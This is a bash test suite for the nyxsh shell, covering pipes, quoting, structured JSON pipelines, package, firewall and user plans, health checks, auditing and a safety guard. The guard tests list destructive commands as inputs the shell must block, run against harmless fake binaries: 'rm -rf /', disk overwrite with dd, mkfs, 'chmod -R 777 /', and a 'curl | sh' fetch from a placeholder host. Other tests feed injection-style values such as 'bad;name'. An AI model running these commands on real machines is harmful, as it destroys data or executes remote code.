#!/usr/bin/env bash
# nyxsh test suite - one self-contained file.
#
#   ./nyxsh_tests.sh [path-to-nyxsh] [options]
#
#   --shell-only         only the non-interactive tests
#   --interactive-only   only the terminal (pty) tests
#   -k TEXT              run only the terminal tests whose name contains TEXT
#   -h, --help           this help
#
# The nyxsh binary is taken from the first argument, then $NYXSH, then
# ./target/release/nyxsh, then next to this script, then $PATH.
#
# Part 1 runs `nyxsh -c '...'` (or a script / stdin) inside a throw-away HOME
# and working directory and compares stdout and exit status: pipes, redirects,
# $?, quoting, globbing, structured pipelines, admin commands, pkg/fw/user
# plans, health, why, findbig, watch, the safety guard and the audit log.
# Part 2 drives a real shell through a pseudo-terminal (python3 required):
# Ctrl-C, Ctrl-Z, fg/bg, job notices, prompt, history, tab completion, the
# safety prompt. Its python source is embedded at the end of this file.
#
# SAFETY: tests of dangerous commands never use real binaries. Fake
# rm/dd/sudo/reboot/apt-get/useradd/ufw/... (which only print
# "EXECUTED-<name>") are put first in PATH, so a bug in nyxsh cannot damage
# the machine. Everything runs in a temporary HOME.
#
# NYX_TEST_GENERIC=1 skips nyxsh-specific tests so the harness itself can be
# sanity-checked against bash.
# Exit status: 0 all passed, 1 some failed, 2 setup problem.

set -u

usage() { sed -n '2,/^# Exit status/p' "$0" | sed 's/^# \{0,1\}//'; }

NYXSH_ARG=""; RUN_SHELL=1; RUN_INTERACTIVE=1; PTY_FILTER=""
while [ $# -gt 0 ]; do
    case "$1" in
        --shell-only)       RUN_INTERACTIVE=0 ;;
        --interactive-only) RUN_SHELL=0 ;;
        -k)                 shift; PTY_FILTER="${1:-}" ;;
        -h|--help)          usage; exit 0 ;;
        -*)                 echo "unknown option: $1 (try --help)" >&2; exit 2 ;;
        *)                  NYXSH_ARG="$1" ;;
    esac
    shift
done

HERE="$(cd "$(dirname "$0")" && pwd)"
NYXSH=""
for cand in "$NYXSH_ARG" "${NYXSH:-}" "./target/release/nyxsh" "$HERE/target/release/nyxsh" "$HERE/../target/release/nyxsh" "$HERE/nyxsh"; do
    [ -n "$cand" ] && [ -x "$cand" ] && { NYXSH="$cand"; break; }
done
if [ -z "$NYXSH" ] && [ -n "$NYXSH_ARG" ] && command -v "$NYXSH_ARG" >/dev/null 2>&1; then NYXSH="$(command -v "$NYXSH_ARG")"; fi
if [ -z "$NYXSH" ] && command -v nyxsh >/dev/null 2>&1; then NYXSH="$(command -v nyxsh)"; fi
GENERIC="${NYX_TEST_GENERIC:-0}"

if [ -z "$NYXSH" ]; then
    echo "cannot find nyxsh (build it first: cargo build --release, or pass its path)" >&2
    exit 2
fi
case "$NYXSH" in /*) ;; *) NYXSH="$(cd "$(dirname "$NYXSH")" && pwd)/$(basename "$NYXSH")" ;; esac

TMP="$(mktemp -d /tmp/nyxsh-test.XXXXXX)"
cleanup() { cd /; /bin/rm -rf "$TMP"; }
trap cleanup EXIT

export HOME="$TMP/home"
WORK="$TMP/work"
FAKEBIN="$TMP/fakebin"
mkdir -p "$HOME" "$WORK" "$FAKEBIN"
export NYX_AUDIT=off
unset NYX_NESTED NYX_SAFE
cd "$WORK" || exit 2

# Fake commands: harmless stand-ins for dangerous programs.
for name in rm dd reboot shutdown poweroff halt sudo curl systemctl journalctl mkfs.ext4 mv chmod \
    apt-get apt-cache apt dpkg-query dnf yum rpm pacman zypper apk useradd userdel usermod gpasswd \
    adduser deluser addgroup delgroup passwd ufw firewall-cmd nft; do
    printf '#!/bin/sh\necho "EXECUTED-$(basename "$0") $*"\n' >"$FAKEBIN/$name"
    chmod +x "$FAKEBIN/$name"
done

if [ -t 1 ]; then G=$'\e[32m'; R=$'\e[31m'; Y=$'\e[33m'; Z=$'\e[0m'; else G=; R=; Y=; Z=; fi
PASS=0; FAIL=0; SKIP=0
NYXTAG=0
begin_nyx() { NYXTAG=1; }
end_nyx()   { NYXTAG=0; }
group()     { printf '\n== %s ==\n' "$1"; }

OUT=; ERR=; RC=0
run() {
    OUT="$(timeout 20 "$@" 2>"$TMP/stderr")"; RC=$?
    ERR="$(cat "$TMP/stderr")"
}

skip_check() {
    if [ "$GENERIC" = 1 ] && [ "$NYXTAG" = 1 ]; then
        SKIP=$((SKIP + 1)); printf '  %sSKIP%s %s\n' "$Y" "$Z" "$1"; return 0
    fi
    return 1
}

ok()   { PASS=$((PASS + 1)); printf '  %sPASS%s %s\n' "$G" "$Z" "$1"; }
bad()  { FAIL=$((FAIL + 1)); printf '  %sFAIL%s %s\n' "$R" "$Z" "$1"; shift; printf '        %s\n' "$@"; }

# t_eq NAME EXPECTED_STDOUT COMMAND_LINE
t_eq() {
    skip_check "$1" && return
    run "$NYXSH" -c "$3"
    if [ "$OUT" = "$2" ]; then ok "$1"; else
        bad "$1" "command : $3" "expected: $(printf %q "$2")" "got     : $(printf %q "$OUT")" "stderr  : $ERR" "status  : $RC"
    fi
}
# t_rc NAME EXPECTED_STATUS COMMAND_LINE
t_rc() {
    skip_check "$1" && return
    run "$NYXSH" -c "$3"
    if [ "$RC" = "$2" ]; then ok "$1"; else
        bad "$1" "command : $3" "expected status $2, got $RC" "stdout  : $OUT" "stderr  : $ERR"
    fi
}
# t_has NAME SUBSTRING COMMAND_LINE   (stdout contains SUBSTRING and status is 0)
t_has() {
    skip_check "$1" && return
    run "$NYXSH" -c "$3"
    case "$OUT" in
        *"$2"*) if [ "$RC" = 0 ]; then ok "$1"; else bad "$1" "command : $3" "status $RC (expected 0)" "stderr : $ERR"; fi ;;
        *) bad "$1" "command : $3" "expected output to contain: $2" "got: $OUT" "stderr: $ERR" ;;
    esac
}
# t_ge NAME MIN COMMAND_LINE          (stdout is a number >= MIN)
t_ge() {
    skip_check "$1" && return
    run "$NYXSH" -c "$3"
    if [ "${OUT:-x}" -ge "$2" ] 2>/dev/null; then ok "$1"; else
        bad "$1" "command : $3" "expected a number >= $2, got: $OUT" "stderr: $ERR"
    fi
}
# t_raw_eq NAME EXPECTED -- command args...     (full control of the command line)
t_raw_eq() {
    local name="$1" expected="$2"; shift 3
    skip_check "$name" && return
    run "$@"
    if [ "$OUT" = "$expected" ]; then ok "$name"; else
        bad "$name" "command : $*" "expected: $(printf %q "$expected")" "got     : $(printf %q "$OUT")" "stderr  : $ERR"
    fi
}
# t_blocked NAME COMMAND_LINE   (guard stops it: status 1, nothing executed)
t_blocked() {
    skip_check "$1" && return
    PATH="$FAKEBIN:$PATH" run "$NYXSH" -c "$2"
    case "$OUT" in
        *EXECUTED*) bad "$1" "command was EXECUTED but should have been blocked" "command: $2" "stdout : $OUT" ;;
        *) if [ "$RC" = 1 ]; then ok "$1"; else bad "$1" "expected status 1, got $RC" "command: $2" "stderr : $ERR"; fi ;;
    esac
}
# t_allowed NAME COMMAND_LINE   (guard lets it through: fake program ran)
t_allowed() {
    skip_check "$1" && return
    PATH="$FAKEBIN:$PATH" run "$NYXSH" -c "$2"
    case "$OUT" in
        *EXECUTED*) ok "$1" ;;
        *) bad "$1" "expected the command to run" "command: $2" "stdout : $OUT" "stderr : $ERR" "status : $RC" ;;
    esac
}

echo "nyxsh under test: $NYXSH"
[ "$GENERIC" = 1 ] && echo "(generic mode: nyxsh-specific tests are skipped)"

# ---------------------------------------------------------------------------
if [ "$RUN_SHELL" = 1 ]; then

group "basics and exit status"
t_eq  "echo"                         "hello"  'echo hello'
t_eq  "false sets \$? to 1"          "1"      'false; echo $?'
t_eq  "true sets \$? to 0"           "0"      'true; echo $?'
t_rc  "exit N is the process status" 3        'exit 3'
t_rc  "command not found -> 127"     127      'definitely-not-a-command-xyz'
t_eq  "semicolon list"               $'1\n2'  'echo 1; echo 2'
t_eq  "&& and || chain"              "yes"    'false && echo no || echo yes'
t_eq  "&& runs the right side"       "ok"     'true && echo ok'
t_eq  "negation with !"              "0"      '! false; echo $?'
t_eq  "pipeline status is last stage" $'0\n1' 'false | true; echo $?; true | false; echo $?'

group "pipes"
t_eq  "two stages"                   "3"      'echo a b c | wc -w | tr -d " "'
t_eq  "three stages"                 "a"      "printf 'b\na\nc\n' | sort | head -1"
t_eq  "builtin feeds an external"    "HELLO"  'echo hello | tr a-z A-Z'
t_eq  "closed pipe does not hang"    "y"      'yes | head -1'
t_eq  "large pipe (100k lines)"      "100000" 'seq 1 100000 | wc -l | tr -d " "'

group "redirection"
t_eq  "> then <"                     "hi"     'echo hi > r1.txt; cat < r1.txt'
t_eq  ">> appends"                   $'a\nb'  'echo a > r2.txt; echo b >> r2.txt; cat r2.txt'
t_eq  "2> to a file"                 "err"    "sh -c 'echo err >&2' 2> r3.txt; cat r3.txt"
t_eq  "2>&1 into a pipe"             $'err\nout' "sh -c 'echo out; echo err >&2' 2>&1 | sort"
t_eq  "&> captures both"             $'err\nout' "sh -c 'echo out; echo err >&2' &> r4.txt; sort r4.txt"
t_eq  "missing input file -> 1"      "1"      'cat < /nonexistent_zzz 2>/dev/null; echo $?'

group "variables and expansion"
t_eq  "assignment"                   "5"      'X=5; echo $X'
t_eq  "braces"                       "5x"     'X=5; echo ${X}x'
t_eq  "quoted variable is one word"  "1"      'X="a b"; printf "%s\n" "$X" | wc -l | tr -d " "'
t_eq  "unquoted variable is split"   "2"      'X="a b"; printf "%s\n" $X | wc -l | tr -d " "'
t_eq  "env prefix for one command"   "bar"    "FOO=bar sh -c 'echo \$FOO'"
t_eq  "export reaches children"      "7"      "export Y=7; sh -c 'echo \$Y'"
t_eq  "unexported stays private"     "unset"  "Z=9; sh -c 'echo \${Z:-unset}'"
t_eq  "command substitution"         "inner"  'echo $(echo inner)'
t_eq  "nested substitution"          "x"      'echo $(echo $(echo x))'
t_eq  "substitution trims newlines"  "[a]"    'echo "[$(printf "a\n\n")]"'
t_eq  "pid variable is numeric"      "ok"     'echo $$ | grep -Eq "^[0-9]+$" && echo ok'
t_eq  "tilde expands to HOME"        "$HOME"  'echo ~'

group "quoting"
t_eq  "single quotes keep spaces"    'a  b'   "echo 'a  b'"
t_eq  "escaped dollar in dquotes"    'a$b'    'echo "a\$b"'
t_eq  "backslash-space is one word"  "1"      'printf "%s\n" a\ b | wc -l | tr -d " "'
t_eq  "comments are ignored"         "hi"     'echo hi # ignored'
t_eq  "empty quotes are an argument" "1"      "sh -c 'echo \$#' _ \"\""
t_rc  "unterminated quote -> 2"      2        "echo 'oops"
t_rc  "dangling pipe -> 2"           2        'echo hi |'

group "globbing"
mkdir -p globdir && touch globdir/a.txt globdir/b.txt globdir/.hidden.txt globdir/c.md
t_eq  "* matches"                    "globdir/a.txt globdir/b.txt" 'echo globdir/*.txt'
t_eq  "? and [] match"               "globdir/a.txt globdir/b.txt" 'echo globdir/[ab].t?t'
t_eq  "dotfiles are not matched"     "globdir/a.txt globdir/b.txt" 'echo globdir/*.txt'
t_eq  "no match stays literal"       'zz*.nomatch'  'echo zz*.nomatch'
t_eq  "quoted glob is not expanded"  'globdir/*.txt' 'echo "globdir/*.txt"'

group "builtins"
t_eq  "cd and pwd"                   "$(cd /tmp && pwd -P)" 'cd /tmp && pwd -P'
t_eq  "cd - goes back"               "/tmp"   'cd /tmp; cd /; cd -'
t_eq  "cd failure -> 1"              "1"      'cd /nonexistent_zzz 2>/dev/null; echo $?'
t_eq  "type reports a builtin"       "cd is a shell builtin" 'type cd'
t_rc  "fg without job control -> 1"  1        'fg 2>/dev/null'

group "scripts and stdin"
printf 'echo "args: $1 $2"\nexit 4\n' > script.nyx
t_raw_eq "script gets arguments"     "args: one two" -- "$NYXSH" script.nyx one two
skip_check "script exit status" || { run "$NYXSH" script.nyx; if [ "$RC" = 4 ]; then ok "script exit status"; else bad "script exit status" "expected 4, got $RC"; fi; }
skip_check "commands from stdin" || { OUT="$(printf 'echo one\necho two\n' | timeout 20 "$NYXSH")"; if [ "$OUT" = $'one\ntwo' ]; then ok "commands from stdin"; else bad "commands from stdin" "got: $OUT"; fi; }

# ---------------------------------------------------------------------------
begin_nyx
group "nyxsh specifics"
t_raw_eq "-c passes \$1 \$2"         "a b" -- "$NYXSH" -c 'echo $1 $2' a b
skip_check "aliases (stdin)" || { OUT="$(printf "alias hi='echo aliased'\nhi\n" | timeout 20 "$NYXSH")"; if [ "$OUT" = "aliased" ]; then ok "aliases (stdin)"; else bad "aliases (stdin)" "got: $OUT"; fi; }
t_has "type knows svc"               "svc is a nyxsh admin command" 'type svc'
t_has "type finds external programs" "/ls"   'type ls'
t_has "help lists admin commands"    "sysinfo" 'help'

group "admin commands run and look right"
t_has "sysinfo"                      "Memory"     'sysinfo'
t_has "disk"                         "Filesystem" 'disk'
t_has "procs"                        "PID"        'procs -n 3'
t_has "net"                          "Interface"  'net'
t_has "ports"                        "Proto"      'ports'
t_has "net listen"                   "Listening on" 'net listen'
t_has "users"                        "User"       'users'
t_has "sysinfo works in a pipeline"  "Host"       'sysinfo | head -1'
t_eq  "no colours when piped"        "0"          'sysinfo | tr -d -c "\033" | wc -c | tr -d " "'
t_ge  "procs -n 3 prints >= 4 lines" 4            'procs -n 3 | wc -l | tr -d " "'
t_ge  "procs sees running processes" 1            'procs -a | wc -l | tr -d " "'
t_eq  "builtin output can be redirected" "Host" 'sysinfo > sysinfo.out; head -1 sysinfo.out | cut -c1-4'
t_rc  "procs rejects a bad sort key" 2            'procs -s bogus 2>/dev/null'
t_rc  "net rejects a bad subcommand" 2            'net bogus 2>/dev/null'

group "svc / logs rewrite (fake systemctl and journalctl)"
PATH="$FAKEBIN:$PATH" t_eq "svc restart"  "EXECUTED-systemctl --no-pager restart nginx.service" 'svc restart nginx'
PATH="$FAKEBIN:$PATH" t_eq "svc failed"   "EXECUTED-systemctl --no-pager --failed"              'svc failed'
PATH="$FAKEBIN:$PATH" t_eq "logs unit"    "EXECUTED-journalctl --no-pager -u sshd.service -n 5" 'logs sshd -n 5'
PATH="$FAKEBIN:$PATH" t_eq "svc in a pipe" "1" 'svc status nginx | wc -l | tr -d " "'
t_rc "svc with no action -> 2"       2   'svc 2>/dev/null'
t_rc "svc restart needs a unit -> 2" 2   'svc restart 2>/dev/null'
t_rc "svc unknown action -> 2"       2   'svc bogus 2>/dev/null'
t_rc "logs -h prints usage -> 2"     2   'logs -h 2>/dev/null'

group "safety guard (fake binaries, nothing real can run)"
t_blocked "rm -rf /etc"              'rm -rf /etc'
t_blocked "rm -rf /"                 'rm -rf /'
t_blocked "rm -fr /usr"              'rm -fr /usr'
t_blocked "rm -rf /* (glob expands)" 'rm -rf /*'
t_blocked "rm -rf \$HOME"            'rm -rf ~'
t_blocked "sudo rm -rf /etc"         'sudo rm -rf /etc'
t_blocked "dd onto a device"         'dd if=/dev/zero of=/dev/sda'
t_blocked "mkfs"                     'mkfs.ext4 /dev/sdb1'
t_blocked "reboot"                   'reboot'
t_blocked "shutdown"                 'shutdown -h now'
t_blocked "systemctl reboot"         'systemctl reboot'
t_blocked "chmod -R on /"            'chmod -R 777 /'
t_blocked "moving /etc away"         'mv /etc /tmp/etc.bak'
t_blocked "curl | sh"                'curl http://example.invalid/x.sh | sh'
t_allowed "rm -rf of a scratch dir"  'rm -rf /tmp/nyxsh-scratch-dir'
t_allowed "rm without -r on /etc"    'rm /etc/hostname-not-real'
t_allowed "mv into /etc is fine"     'mv somefile /etc'
t_allowed "dd to /dev/null is fine"  'dd if=/dev/zero of=/dev/null count=1'
t_allowed "safe off disables guard"  'safe off; rm -rf /etc'
skip_check "NYX_SAFE=0 disables guard" || { NYX_SAFE=0 PATH="$FAKEBIN:$PATH" run "$NYXSH" -c 'rm -rf /etc'; case "$OUT" in *EXECUTED*) ok "NYX_SAFE=0 disables guard";; *) bad "NYX_SAFE=0 disables guard" "got: $OUT";; esac; }
skip_check "guard explains itself" || { PATH="$FAKEBIN:$PATH" run "$NYXSH" -c 'rm -rf /etc'; case "$ERR" in *"safety check"*refused*|*"safety check"*) ok "guard explains itself";; *) bad "guard explains itself" "stderr: $ERR";; esac; }

group "audit trail"
skip_check "audit log records commands" || {
    M1="audit_marker_${$}_1"
    NYX_AUDIT=all run "$NYXSH" -c "echo $M1"
    LOG="$(NYX_AUDIT=off "$NYXSH" -c 'audit status' | sed -n 's/^audit log: *//p')"
    if [ -n "$LOG" ] && grep -q "cmd=echo $M1" "$LOG" 2>/dev/null; then ok "audit log records commands"; else bad "audit log records commands" "log file: ${LOG:-<none>}"; fi
}
skip_check "audit mode off writes nothing" || {
    M2="audit_marker_${$}_2"
    NYX_AUDIT=off run "$NYXSH" -c "echo $M2"
    if grep -q "$M2" "$LOG" 2>/dev/null; then bad "audit mode off writes nothing" "found marker in $LOG"; else ok "audit mode off writes nothing"; fi
}
skip_check "audit elevated logs sudo lines" || {
    M3="audit_marker_${$}_3"
    NYX_AUDIT=elevated run "$NYXSH" -c "echo sudo $M3"
    if grep -q "cmd=echo sudo $M3" "$LOG" 2>/dev/null; then ok "audit elevated logs sudo lines"; else bad "audit elevated logs sudo lines" "log: $LOG"; fi
}
skip_check "audit records blocked commands" || {
    NYX_AUDIT=all PATH="$FAKEBIN:$PATH" run "$NYXSH" -c 'rm -rf /etc'
    if grep -q 'note="BLOCKED' "$LOG" 2>/dev/null; then ok "audit records blocked commands"; else bad "audit records blocked commands" "log: $LOG"; fi
}
skip_check "audit file is private (0600)" || {
    case "$LOG" in
        "$HOME"/*) P="$(stat -c %a "$LOG")"; if [ "$P" = 600 ]; then ok "audit file is private (0600)"; else bad "audit file is private (0600)" "mode is $P"; fi ;;
        *) SKIP=$((SKIP + 1)); printf '  %sSKIP%s audit file is private (log is outside HOME, running as root?)\n' "$Y" "$Z" ;;
    esac
}

group "structured pipelines (data from JSON files)"
cat > servers.json <<'EOF'
[
 {"host":"web1","cpu":12.5,"mem":40,"env":"prod","up":true},
 {"host":"web2","cpu":71.0,"mem":85,"env":"prod","up":true},
 {"host":"db1","cpu":55.2,"mem":91,"env":"prod","up":false},
 {"host":"dev1","cpu":3.1,"mem":10,"env":"dev","up":true}
]
EOF
cat > people.json <<'EOF'
[{"name":"John Doe","n":1},{"name":"Amy","n":2}]
EOF
cat > nested.json <<'EOF'
{"a":{"b":5},"list":[1,2,3]}
EOF
cat > esc.json <<'EOF'
[{"s":"x\ty\u0041"}]
EOF
J='cat servers.json | from json'
t_eq  "from json | count"             "4"   "$J | count"
t_eq  "where, word operators"         "2"   "$J | where cpu gt 50 | count"
t_eq  "where, quoted expression"       "2"   "$J | where 'cpu > 50' | count"
t_eq  "where ... and ..."              "2"   "$J | where env eq prod and up eq true | count"
t_eq  "where == on strings"            "web1" "$J | where 'host == web1' | get host"
t_eq  "where with or and parentheses"  "2"   "$J | where '(cpu > 50 or env == dev) and up == true' | count"
t_eq  "where not"                      "db1" "$J | where not up | get host"
t_eq  "where =~ (contains)"            "2"   "$J | where host =~ web | count"
t_eq  "sort ascending"                 $'dev1\nweb1\ndb1\nweb2' "$J | sort cpu | get host"
t_eq  "sort -r then first"             "web2" "$J | sort cpu -r | first 1 | get host"
t_eq  "last 2"                         $'db1\nweb2' "$J | sort cpu | last 2 | get host"
t_eq  "select + to json -c"            '[{"host":"web1","cpu":12.5}]' "$J | select host cpu | first 1 | to json -c"
t_eq  "sum"                            "226"  "$J | sum mem"
t_eq  "avg"                            "56.5" "$J | avg mem"
t_eq  "max"                            "71"   "$J | max cpu"
t_eq  "min"                            "3.1"  "$J | min cpu"
t_eq  "sum of floats rounds sensibly"  "141.8" "$J | sum cpu"
t_eq  "to csv"                         $'host,mem\nweb1,40\nweb2,85' "$J | select host mem | first 2 | to csv"
t_eq  "json round trip"                "4"    "$J | to json -c | from json | count"
t_eq  "get a nested field"             "5"    'cat nested.json | from json | get a.b'
t_eq  "get a list, count it"           "3"    'cat nested.json | from json | get list | count'
t_eq  "structured sort of a list"      "db1"  "$J | get host | sort | first 1"
t_eq  "external sort still works"      $'a\nb' "printf 'b\na\n' | sort"
t_eq  "table into an external program" "Host CPU" "$J | select host cpu | head -1 | tr -s ' '"
t_eq  "quoted multi-word literal"      "1"    'cat people.json | from json | where name eq "John Doe" | get n'
t_eq  "whole expression in quotes"     "1"    "cat people.json | from json | where 'name == \"John Doe\"' | get n"
t_eq  "json escapes survive"           $'x\tyA' 'cat esc.json | from json | to json -c | from json | get s'
t_eq  "redirect a table to a file"     "3"    "$J | where up eq true | to json > up.json; cat up.json | from json | count"

group "structured pipelines (plain text input)"
t_eq  "count lines"                    "3"      "printf 'a\nb\nc\n' | count"
t_eq  "filter lines"                   "banana" "printf 'apple\nbanana\ncherry\n' | where line =~ an | get line"
t_eq  "first lines"                    $'a\nb'  "printf 'a\nb\nc\n' | first 2"

group "structured pipelines (live system data)"
t_ge  "procs | count"                  1  'procs | count'
t_eq  "procs filtered by pid"          "1" 'procs | where pid eq $$ | count'
t_eq  "procs -n limits rows"           "2" 'procs -n 2 | count'
t_ge  "procs with a size literal"      1  'procs | where rss gt 1K | count'
t_eq  "procs sort | first | get"       "1" 'procs | sort mem -r | first 1 | get pid | count'
t_ge  "disk | count"                   1  'disk | count'
t_eq  "users: root has uid 0"          "root" 'users | where uid eq 0 | get user'
t_eq  "sysinfo | get host"             "$(cat /proc/sys/kernel/hostname)" 'sysinfo | get host'
t_eq  "sysinfo json round trip"        "$(uname -r)" 'sysinfo | to json | from json | get kernel'
t_eq  "sysinfo nested get"             "1" 'sysinfo | get memory.total | count'
t_eq  "net: loopback is listed"        "1" 'net | where interface eq lo | count'
t_ge  "ports | count"                  0  'ports | count'
t_ge  "ports filtered by exposure"     0  "ports | where 'exposure == \"all interfaces\"' | count"

group "structured pipelines (errors)"
t_rc  "where needs piped input"        2 'where cpu gt 1 2>/dev/null'
t_rc  "unknown column in where"        2 'procs | where nosuchcol eq 1 2>/dev/null'
t_rc  "select unknown column"          2 'procs | select nosuch 2>/dev/null'
t_rc  "sum of a text column"           2 "$J | sum host 2>/dev/null"
t_rc  "from json rejects garbage"      2 'echo nope | from json 2>/dev/null'
t_rc  "to needs a format"              2 'procs | to 2>/dev/null'
t_rc  "from needs a known format"      2 'echo x | from xml 2>/dev/null'

group "Phase B: pkg / fw / user (plans only, fake binaries first in PATH)"
FX="$TMP/os"; mkdir -p "$FX"
printf 'ID=ubuntu\nID_LIKE=debian\n' > "$FX/ubuntu"
printf 'ID=fedora\n' > "$FX/fedora"
printf 'ID=arch\n' > "$FX/arch"
printf 'ID="opensuse-leap"\nID_LIKE="suse opensuse"\n' > "$FX/suse"
printf 'ID=alpine\n' > "$FX/alpine"
printf 'ID=plan9\n' > "$FX/plan9"
# pk DISTRO <test function and its arguments>
pk()  { NYX_OS_RELEASE="$FX/$1" PATH="$FAKEBIN:$PATH" "${@:2}"; }
# fwt BACKEND <test function and its arguments>
fwt() { NYX_FW="$1" PATH="$FAKEBIN:$PATH" "${@:2}"; }

pk ubuntu t_has "pkg install (apt)"            "apt-get install nginx"            'pkg --dry install nginx'
pk ubuntu t_has "pkg install -y (apt)"         "apt-get install -y nginx"         'pkg --dry install -y nginx'
pk fedora t_has "pkg install (dnf)"            "dnf install -y nginx"             'pkg --dry install nginx -y'
pk arch   t_has "pkg install (pacman)"         "pacman -S --noconfirm nginx"      'pkg --dry install nginx -y'
pk suse   t_has "pkg install (zypper)"         "zypper --non-interactive install nginx" 'pkg --dry install nginx -y'
pk alpine t_has "pkg install (apk)"            "apk add nginx"                    'pkg --dry install nginx'
pk ubuntu t_has "pkg remove"                   "apt-get remove nginx"             'pkg --dry remove nginx'
pk ubuntu t_has "pkg search"                   "apt-cache search web server"      'pkg --dry search web server'
pk ubuntu t_has "pkg update"                   "apt-get update"                   'pkg --dry update'
pk ubuntu t_has "pkg outdated"                 "apt list --upgradable"            'pkg --dry outdated'
pk ubuntu t_has "pkg installed"                "dpkg-query"                       'pkg --dry installed'
pk ubuntu t_has "pkg runs the planned command" "apt-get install nginx"            'pkg install nginx'
pk ubuntu t_rc  "pkg: no package given"        2 'pkg install 2>/dev/null'
pk ubuntu t_rc  "pkg: unknown action"          2 'pkg bogus 2>/dev/null'
pk ubuntu t_rc  "pkg: bad package name"        2 "pkg --dry install 'bad;name' 2>/dev/null"
pk ubuntu t_rc  "pkg: option injection refused" 2 'pkg --dry install --allow-unauthenticated x 2>/dev/null'
pk plan9  t_rc  "pkg: unsupported distribution" 2 'pkg --dry install nginx 2>/dev/null'

fwt ufw      t_has "fw allow a port (ufw)"      "ufw allow 443/tcp"               'fw --dry allow 443/tcp'
fwt ufw      t_has "fw allow a service (ufw)"   "ufw allow ssh"                   'fw --dry allow ssh'
fwt ufw      t_has "fw deny a range (ufw)"      "ufw deny 8000:8100/tcp"          'fw --dry deny 8000:8100/tcp'
fwt ufw      t_has "fw status (ufw)"            "ufw status verbose"              'fw --dry status'
fwt ufw      t_has "fw enable --yes"            "ufw --force enable"              'fw --dry enable --yes'
fwt ufw      t_has "fw runs the planned command" "ufw status verbose"             'fw status'
fwt ufw      t_rc  "fw enable needs --yes"      2 'fw --dry enable 2>/dev/null'
fwt ufw      t_rc  "fw range needs a protocol"  2 'fw --dry allow 8000:8100 2>/dev/null'
fwt ufw      t_rc  "fw rejects a bad port"      2 'fw --dry allow 70000 2>/dev/null'
fwt ufw      t_rc  "fw rejects metacharacters"  2 "fw --dry allow 'x;y' 2>/dev/null"
fwt firewalld t_has "fw allow (firewalld)"      "--permanent --add-port=443/tcp"  'fw --dry allow 443/tcp'
fwt firewalld t_has "fw reloads after a change" "firewall-cmd --reload"           'fw --dry allow 443/tcp'
fwt firewalld t_has "fw deny a service (firewalld)" "--remove-service=ssh"        'fw --dry deny ssh'
fwt nft      t_has "fw status (nft)"            "nft list ruleset"                'fw --dry status'
fwt nft      t_rc  "fw allow unsupported on nft" 2 'fw --dry allow 22/tcp 2>/dev/null'

pk ubuntu t_has "user add"                      "useradd -m -s /bin/bash bob"     'user --dry add bob'
pk ubuntu t_has "user sudo (sudo group)"        "usermod -aG sudo bob"            'user --dry sudo bob'
pk fedora t_has "user sudo (wheel group)"       "usermod -aG wheel bob"           'user --dry sudo bob'
pk alpine t_has "user add (alpine)"             "adduser -D -s /bin/ash bob"      'user --dry add bob'
pk ubuntu t_has "user del --purge"              "userdel -r bob"                  'user --dry del bob --purge'
pk ubuntu t_has "user lock"                     "usermod -L bob"                  'user --dry lock bob'
pk ubuntu t_rc  "user del root refused"         2 'user --dry del root 2>/dev/null'
pk ubuntu t_rc  "user bad name refused"         2 "user --dry add 'Bad Name' 2>/dev/null"
pk ubuntu t_rc  "user refuses to lock yourself" 2 "user --dry lock $(id -un) 2>/dev/null"
pk ubuntu t_eq  "user list is the users table"  "root" 'user list | where uid eq 0 | get user'
t_has "user show runs id"  "uid=0" 'user show root'
t_has "type knows pkg"     "distro-neutral" 'type pkg'

group "Phase B: health (fixture /proc, fake systemctl and timedatectl)"
HB="$TMP/healthbin"; mkdir -p "$HB"
cat > "$HB/systemctl" <<'EOF'
#!/bin/sh
case "$1" in
  is-active)  exit "${NYX_TEST_ACTIVE_RC:-0}" ;;
  is-enabled) exit "${NYX_TEST_ENABLED_RC:-0}" ;;
  show) [ -n "$NYX_TEST_SHOW" ] && cat "$NYX_TEST_SHOW"; exit 0 ;;
  *) case "$*" in *--failed*) [ -n "$NYX_TEST_FAILED" ] && cat "$NYX_TEST_FAILED"; exit 0 ;; esac ;;
esac
exit "${NYX_TEST_SVC_RC:-0}"
EOF
cat > "$HB/timedatectl" <<'EOF'
#!/bin/sh
echo "${NYX_TEST_NTP:-yes}"
EOF
cat > "$HB/journalctl" <<'EOF'
#!/bin/sh
printf 'log line A\nlog line B\nlog line C\n'
EOF
cat > "$HB/nginx" <<'EOF'
#!/bin/sh
if [ "${NYX_TEST_NGINX_RC:-0}" = 0 ]; then echo "nginx: configuration file test is successful" >&2; exit 0; fi
echo "nginx: [emerg] unexpected end of file" >&2
exit 1
EOF
chmod +x "$HB"/*
BAD="$TMP/procbad"; mkdir -p "$BAD/4242" "$BAD/4243"
printf 'MemTotal: 1000000 kB\nMemAvailable: 20000 kB\nSwapTotal: 1000000 kB\nSwapFree: 50000 kB\n' > "$BAD/meminfo"
printf '9.00 8.00 7.00 1/100 1234\n' > "$BAD/loadavg"
printf 'processor\t: 0\nprocessor\t: 1\n' > "$BAD/cpuinfo"
printf '4242 (zed) Z 1 1 1 0 -1 0\n' > "$BAD/4242/stat"
printf '4243 (zed) Z 1 1 1 0 -1 0\n' > "$BAD/4243/stat"
GOOD="$TMP/procgood"; mkdir -p "$GOOD"
printf 'MemTotal: 1000000 kB\nMemAvailable: 900000 kB\nSwapTotal: 0 kB\nSwapFree: 0 kB\n' > "$GOOD/meminfo"
printf '0.10 0.10 0.10 1/100 1234\n' > "$GOOD/loadavg"
printf 'processor\t: 0\n' > "$GOOD/cpuinfo"
printf 'foo.service loaded failed failed Foo daemon\n' > "$TMP/failed.txt"
: > "$TMP/nofailed.txt"
# hb PROC_ROOT FAILED_FILE NTP <test function and its arguments>
hb() { NYX_PROC_ROOT="$1" NYX_TEST_FAILED="$2" NYX_TEST_NTP="$3" NYX_OS_RELEASE="$FX/ubuntu" NYX_REBOOT_FILE="${NYX_REBOOT_FILE:-$TMP/no-reboot}" PATH="$HB:$PATH" "${@:4}"; }

hb "$BAD" "$TMP/failed.txt" no t_eq  "health flags critical memory"   "crit" 'health | where check eq memory | get status'
hb "$BAD" "$TMP/failed.txt" no t_eq  "health flags critical swap"     "crit" 'health | where check eq swap | get status'
hb "$BAD" "$TMP/failed.txt" no t_eq  "health flags critical load"     "crit" 'health | where check eq load | get status'
hb "$BAD" "$TMP/failed.txt" no t_eq  "health flags zombies"           "warn" 'health | where check eq zombies | get status'
hb "$BAD" "$TMP/failed.txt" no t_eq  "health flags missing time sync" "warn" "health | where check eq 'time sync' | get status"
hb "$BAD" "$TMP/failed.txt" no t_eq  "health flags failed units"      "warn" "health | where check eq 'failed units' | get status"
